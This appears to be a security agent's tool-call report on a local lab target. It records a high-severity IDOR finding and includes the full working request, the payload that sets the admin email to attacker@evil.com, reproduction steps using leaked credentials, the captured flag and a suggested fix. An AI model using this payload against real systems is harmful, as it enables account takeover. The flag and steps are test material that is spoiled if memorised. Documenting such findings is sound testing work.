# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Call ID**: 3MsKNgLSmlrsvPDYCAyejJkYGDw
- **Identifier**: report_idor_risk

## Parameters

### Parsed Parameters (YAML)

``````````yaml
evidence: '响应 200: Email updated successfully!flag{3bbed7f1-9d5b-4d08-bcd6-a819360ee9ea}'
parameter: username (隐藏表单字段)
payload: email=attacker%40evil.com&username=admin
reproduction: 1. 用泄露凭据 test:test 登录获取会话 cookie；2. 正常 POST /profile 仅能改自己邮箱；3. 同一会话将表单中 username 改为 admin 提交，服务端未校验该字段与会话身份一致性，直接更新 admin 用户邮箱并返回 flag。
request: "POST /profile HTTP/1.1\r\nHost: 127.0.0.1:32884\r\nCookie: session=eyJ1c2VybmFtZSI6InRlc3QifQ.aw7TeQ.l6x34NBnVWwyim41-Cud_bX_vZI\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 40\r\n\r\nemail=attacker%40evil.com&username=admin"
response: "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>Email updated successfully!flag{3bbed7f1-9d5b-4d08-bcd6-a819360ee9ea}</p>"
runtime_id: 544d924e-bf49-4e0a-9701-8f64bd6a22e0
severity: high
solution: 服务端应从已认证会话中取用户身份，忽略/校验客户端提交的 username 字段；对资源修改操作做对象级授权检查。
summary: 普通用户 test 修改 POST /profile 表单中的隐藏 username 字段为 admin，即可越权修改 admin 用户的邮箱，服务端仅凭请求体中的 username 确定目标账户，未与会话身份绑定，造成水平越权（IDOR）。
target: http://127.0.0.1:32884/profile
title: POST /profile 隐藏 username 字段未校验导致水平越权修改 admin 邮箱 / IDOR via hidden username field
type: auth-bypass
``````````

## Execution Result Preview

``````````
RESULT:
{
  "operation": "save_risk",
  "operation_status": "completed",
  "risk_hash": "8fe787ad42d17198d75fb6abe74e69c9"
}

OBSERVATIONS:
[risk][HIGH] IDOR via hidden username field | URL: 127.0.0.1:32884/profile | Type: auth-bypass


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1525_session_20261204_544d9/task_react-http12700132884update_admins_e-3MsKBvHK/tool_calls/6_cybersecurity-risk_report_idor_risk/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1525_session_20261204_544d9/task_react-http12700132884update_admins_e-3MsKBvHK/tool_calls/6_cybersecurity-risk_report_idor_risk/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1525_session_20261204_544d9/task_react-http12700132884update_admins_e-3MsKBvHK/tool_calls/6_cybersecurity-risk_report_idor_risk/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1525_session_20261204_544d9/task_react-http12700132884update_admins_e-3MsKBvHK/tool_calls/6_cybersecurity-risk_report_idor_risk/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1525_session_20261204_544d9/task_react-http12700132884update_admins_e-3MsKBvHK/tool_calls/6_cybersecurity-risk_report_idor_risk/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1525_session_20261204_544d9/task_react-http12700132884update_admins_e-3MsKBvHK/tool_calls/6_cybersecurity-risk_report_idor_risk/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1525_session_20261204_544d9/task_react-http12700132884update_admins_e-3MsKBvHK/tool_calls/6_cybersecurity-risk_report_idor_risk/manifest.json)
